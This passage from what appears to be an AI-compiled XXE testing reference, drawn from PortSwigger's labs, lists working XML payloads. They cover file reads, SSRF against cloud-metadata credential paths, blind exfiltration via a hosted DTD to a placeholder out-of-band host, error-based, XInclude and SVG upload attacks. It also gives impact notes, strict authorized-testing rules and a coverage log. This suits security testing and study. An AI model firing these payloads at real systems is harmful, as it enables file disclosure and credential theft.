  rejects — the blind material notes this for newline characters in
  files such as `/etc/passwd`.
- Bypass: use a single-line proof file (for example
  `/etc/hostname`) for the OOB URL-embedding chain, and use the
  error channel (which embeds contents in a filename inside an
  error message, not a URL) for multi-line files such as
  `/etc/passwd`. If OOB exfiltration of one file fails while OOB
  detection succeeds, switch file/channel before concluding the
  exfiltration lane is closed.

### I. Troubleshooting mismatches (parser strictness, not defenses)

- `DOCTYPE` name: examples use `foo`, `test`, `stockCheck`, and
  `message` interchangeably. If a payload is rejected for
  well-formedness, retry with the `DOCTYPE` name equal to the
  document's real root element name.
- Entity must be referenced to be evaluated (regular entities): an
  unreferenced `<!ENTITY xxe ...>` definition alone triggers
  nothing. Parameter entities are the exception — their reference
  sits inside the DTD itself.
- One node at a time: a payload that references the entity in a
  node the application never echoes looks identical to a blocked
  payload. Sweep nodes individually before escalating lanes.
- XML validity: unescaped `&`, `<`, or quotes inside values break
  the document. Keep every payload well-formed; use XML character
  references where the DTD chains require them (`&#x25;`,
  `&#x26;`, `&#x27;`).

## Payloads — grouped functional payload strings (file retrieval, SSRF, blind OOB, parameter-entity, error-based, XInclude, SVG).

All payloads use the labs' element names where a full document is
shown; adapt root/field names to the target. Replace
`<YOUR-OOB-HOST>` and `YOUR-DTD-URL` with your own infrastructure.
Proof files are the labs' harmless files (`/etc/passwd`,
`/etc/hostname`); on an authorized target, read only harmless proof
files sufficient to demonstrate the issue.

### File retrieval (in-band)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

Lab variant (identical entity, different `DOCTYPE` name):

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
```

### SSRF (in-band, two-way when reflected)

Generic internal target (topic-page example):

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://internal.vulnerable-website.com/"> ]>
```

Cloud-metadata walk (lab; advance one segment per request):

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

### Blind OOB — detection (regular entity)

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://<YOUR-OOB-HOST>"> ]>
```

Use with `&xxe;` in a data value. Poll the OOB listener for DNS/HTTP.

### Blind OOB — detection (parameter entity)

```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://<YOUR-OOB-HOST>"> %xxe; ]>
```

Lab form:

```xml
<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://<YOUR-OOB-HOST>"> %xxe; ]>
```

No body reference needed; the `%xxe;` inside the DTD drives the fetch.

### Parameter-entity — external DTD invocation (shared trigger for exfiltration and error chains)

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
```

### Blind OOB — exfiltration (malicious external DTD, hosted file)

```dtd
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<YOUR-OOB-HOST>/?x=%file;'>">
%eval;
%exfil;
```

Invoke with the shared trigger above. File contents arrive in the
OOB interaction (query string `x`).

### Error-based — external DTD (hosted file)

Topic-page naming:

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

Lab naming variant:

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
```

Invoke with the shared trigger above. File contents appear in the
returned parser error, embedded in the nonexistent filename.

### Error-based — local DTD repurposing (single submitted document, no egress)

Discovery probe:

```xml
<!DOCTYPE foo [<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd"> %local_dtd; ]>
```

Full chain (GNOME/Yelp DTD, `ISOamso` entity):

```xml
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

### XInclude

Parameter/fragment value (single controlled value embedded server-side):

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

### SVG (image upload)

File content for upload as an avatar/image:

```xml
<?xml version="1.0" standalone="yes"?><!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]><svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"><text font-size="16" x="0" y="16">&xxe;</text></svg>
```

OOB variant for SVG pipelines that do not render text: replace the
`file://` entity with an OOB `http://<YOUR-OOB-HOST>` entity (same
shape as blind OOB detection) and poll the listener; resolution at
processing time is the signal even if the rendered image shows
nothing.

### Content-type switching (request-shape change, not an entity payload)

```http
POST /action HTTP/1.0
Content-Type: text/xml
Content-Length: 52

<?xml version="1.0" encoding="UTF-8"?><foo>bar</foo>
```

Equivalent-functionality check first; entity payloads from the groups
above are then injected into the XML form of the body.

## Impact notes — what a confirmed finding proves.

- In-band file retrieval (Probe 2 / Test case 1) proves the server's
  XML parser resolves attacker-defined external entities and that
  resolved content reaches the response. The demonstrated impact is
  disclosure of server filesystem contents reachable by the parser's
  privileges, proven with a harmless file. It does not by itself
  prove arbitrary-file write, code execution, or access to any
  specific sensitive file — claim only what the proof file
  demonstrates, and note the parser's read reach as the boundary.
- XXE-to-SSRF (Test case 2) proves the server can be made to issue
  HTTP requests to URLs the attacker chooses and, when reflected,
  return the fetched response. That is two-way interaction with
  back-end/internal systems from the server's network position. In
  the lab the escalation reaches cloud instance-metadata credentials;
  on a real target, the proven impact is whatever internal response
  was actually returned — do not extrapolate to credential theft
  unless a metadata/credential response was actually observed, and
  never use a returned credential.
- Blind OOB interaction (Test cases 3–4) proves external-entity
  resolution and outbound network egress from the parser, even with
  no data in any response. A DNS/HTTP callback tied to a unique
  token is itself the proof; it establishes the vulnerability and
  the SSRF primitive (the server issues attacker-influenced
  requests), while data impact still needs Test case 5 or 6.
- Blind OOB exfiltration (Test case 5) proves data can leave the
  server to an attacker-controlled system through the XML parser —
  filesystem disclosure without any in-band channel.
- Error-based retrieval (Test cases 6 and 9) proves filesystem
  disclosure through returned parser errors, including — for the
  local-DTD form — with no network egress at all. The local-DTD
  proof additionally shows that blocking outbound connections alone
  does not remediate the parser misconfiguration.
- XInclude retrieval (Test case 7) proves file disclosure through a
  path that needs no `DOCTYPE` control and therefore survives
  defenses aimed only at `DOCTYPE`/entity definitions. The fix
  boundary is XInclude support itself.
- SVG/upload XXE (Test case 8) proves the vulnerability lives in a
  server-side processing pipeline (image/document handling), not in
  a directly XML-facing endpoint — the attack surface is the upload
  feature and its processing library.
- Escalation boundary stated on the topic page: XXE can escalate to
  compromise of the underlying server or other back-end
  infrastructure by leveraging SSRF. Treat that as a plausible
  escalation path to investigate within scope, not as proven impact
  for every XXE finding. The PortSwigger XXE material teaches no
  direct code-execution technique; do not claim RCE from XXE alone
  without separate, demonstrated evidence.
- Prevention signal (for remediation wording): the topic page's
  position is that XXE arises because the parsing library supports
  dangerous XML features the application does not need, and that
  disabling resolution of external entities plus disabling XInclude
  support is generally sufficient. A finding report should name
  both settings, since fixing only one leaves the other lane open.

## Safe-testing notes — no destructive commands, OOB only via own infrastructure, read only harmless proof files on authorized test targets, no file writes outside own test objects.

- Authorization first: test only in-scope assets under an active
  authorization (program rules, lab instance, or explicit written
  permission). This file is reference material only and authorizes
  nothing. Re-verify scope live before testing; unknown means out
  of scope.
- Own OOB infrastructure only: OOB payloads, collaborator
  subdomains, and hosted DTDs must point at systems you control
  (your own Collaborator/listener, your own server, or a
  lab-provided exploit server inside a lab). Never direct a target
  server at a third party's host, a public service you do not
  operate, or another researcher's listener. Use a unique
  subdomain/token per probe so callbacks are attributable and no
  other tester's traffic is mixed in.
- Harmless proof files only: on an authorized target, demonstrate
  with files whose disclosure proves the issue without exposing
  secrets — the labs use `/etc/passwd` and `/etc/hostname` for
  exactly this reason. Do not read application config, keys,
  credentials, session stores, databases, backups, or user data.
  Stop at the minimum proof that establishes the lane; do not
  enumerate the filesystem, do not pivot through internal services
  beyond what scope and the finding's proof require, and never use,
  replay, or retain any credential material that a response happens
  to contain — report its presence in redacted form and stop.
- No destructive or disruptive payloads: no denial-of-service
  constructions (entity-expansion / "billion laughs" style
  payloads are not part of this material and must not be tested),
  no destructive commands, no file writes, no state changes outside
  your own test objects, no requests that mutate back-end state via
  SSRF (read-only GET-equivalent fetches for proof only, and only
  where scope permits SSRF proof at all).
- No file writes outside own test objects: the only files you
  create are your own hosted DTD on your own server and your own
  local SVG/probe files. Never attempt to write to the target
  filesystem, and never use XXE-adjacent tricks to place files on
  the target.
- Egress and internal targeting restraint: SSRF proof targets must
  be in scope. Do not scan internal networks, probe internal ports,
  or hammer metadata endpoints. One root fetch plus a short,
  deliberate path walk (as in the lab) is the pattern; a broad
  internal scan is not.
- Upload-lane restraint: upload SVG/probe files only to your own
  test account's objects (your own comment/avatar), and delete or
  leave clearly-marked test objects per program rules. Do not
  upload payloads that other users would execute or view as active
  content beyond the processing proof.
- Evidence handling: keep request/response evidence, OOB interaction
  logs (with your own tokens), and the exact payload used. Redact
  any sensitive content that appears incidentally. A callback log
  entry alone, without the triggering request and token, is weak
  evidence — keep all three together.
- If a probe returns unexpected sensitive data, stop that lane
  immediately, preserve only a redacted record, and report through
  the program's channel. Do not expand the read to "confirm" with
  more sensitive files.

## Coverage — labs enumerated (count), pages fetched, gaps (record load failures, do NOT invent content).

Labs enumerated: 9 of 9 expected labs verified against official
pages on 2026-11-14. No additional XXE lab surfaced in the searches
run for this distillation, and no lab was found removed. One title
wording difference was found: the expected list named lab 9
"Exploiting XXE by repurposing a local DTD"; the official title is
"Exploiting XXE to retrieve data by repurposing a local DTD". All
other expected titles match the official titles. Levels: labs 1–2
Apprentice; labs 3–8 Practitioner; lab 9 Expert. Levels for labs 1,
5, 7, and 8 were confirmed in official-page excerpts; levels for
labs 2, 3, 4, 6, and 9 follow the topic grouping / lab-page
classification as returned in search results and the distillation
brief, and were not individually re-confirmed from a fully fetched
lab page (see gaps).

1. Exploiting XXE using external entities to retrieve files
   (Apprentice) — covered.
2. Exploiting XXE to perform SSRF attacks (Apprentice) — covered.
3. Blind XXE with out-of-band interaction (Practitioner) — covered.
4. Blind XXE with out-of-band interaction via XML parameter
   entities (Practitioner) — covered.
5. Exploiting blind XXE to exfiltrate data using a malicious
   external DTD (Practitioner) — covered.
6. Exploiting blind XXE to retrieve data via error messages
   (Practitioner) — covered.
7. Exploiting XInclude to retrieve files (Practitioner) — covered.
8. Exploiting XXE via image file upload (Practitioner) — covered.
9. Exploiting XXE to retrieve data by repurposing a local DTD
   (Expert) — covered.

Pages fetched:

- Main topic page `https://portswigger.net/web-security/xxe`:
  fetched in full via browser.open (181 lines) — what XXE is, how it
  arises, attack types, file retrieval, SSRF, blind XXE overview,
  XInclude, file upload, modified content type, finding/testing,
  prevention.
- All-labs index
  `https://portswigger.net/web-security/all-labs#xml-external-entity-xxe-injection`:
  fetched via browser.open, but the text render contained only
  topic headings — the XXE lab list itself did not render, so the
  lab count could not be confirmed from that page alone.
- All nine lab pages plus the blind sub-page were verified through
  official-page content returned by browser.search (descriptions,
  levels where shown, solution steps, and payload strings in search
  excerpts). Lab URLs in Sources are the verbatim URLs returned for
  those official pages, except lab 2, whose URL was never returned
  verbatim and is therefore not recorded.

Gaps / load failures (content NOT invented to fill these):

- Blind sub-page full fetch failed: browser.open of
  `https://portswigger.net/web-security/xxe/blind` returned an
  upstream 429 ("maximum number of requests allowed") after 3
  attempts on 2026-11-14. Per handling instructions the request was
  not retried. Blind-technique details in this file (OOB detection,
  parameter entities, malicious external DTD, error-based retrieval,
  local DTD repurposing, the internal-vs-external DTD nesting rule,
  and the newline/URL-validation caveat) come from official-page
  search excerpts for that sub-page and for labs 3–6 and 9, which
  quote the same material. A future full fetch of the blind page
  should be used to re-verify the parameter-entity OOB payload shape
  and the local-DTD discovery-probe wording, which rest here on
  excerpts plus the lab pages.
- Lab 2 (SSRF) page URL not captured verbatim: no official search
  result returned the lab page URL, so none is listed. The lab's
  description (simulated EC2 metadata endpoint at
  `http://169.254.169.254/`, IAM secret objective) and stepwise
  walk were verified from official excerpts.
- SVG payload tail: the official excerpt for lab 8 confirmed the
  SVG head (`DOCTYPE`/`file:///etc/hostname` entity), the Apache
  Batik processing, the avatar/comment flow, and the `/etc/hostname`
  proof, but truncated before the full `<svg>`/`<text>` element.
  The complete SVG string in Test case 8 / Payloads uses the
  standard SVG form (SVG root + `<text>&xxe;</text>`) corroborated
  across multiple writeups quoting the lab; only the
  presentational attributes (dimensions, font size) vary between
  those sources, and they do not affect the XXE mechanism.
- All-labs render gap: because the lab list did not render in the
  text fetch, a newly added tenth XXE lab (if one exists but is not
  yet indexed in search results) cannot be ruled out from that page
  alone. The count of 9 rests on the expected list matching every
  official lab page found in search on 2026-11-14.
- No lab was opened, attempted, or solved, and no PortSwigger
  account was created, per the task constraints. Nothing in this
  file rests on hands-on lab execution; solution-step ordering
  follows the official lab solution text as excerpted in search
  results.
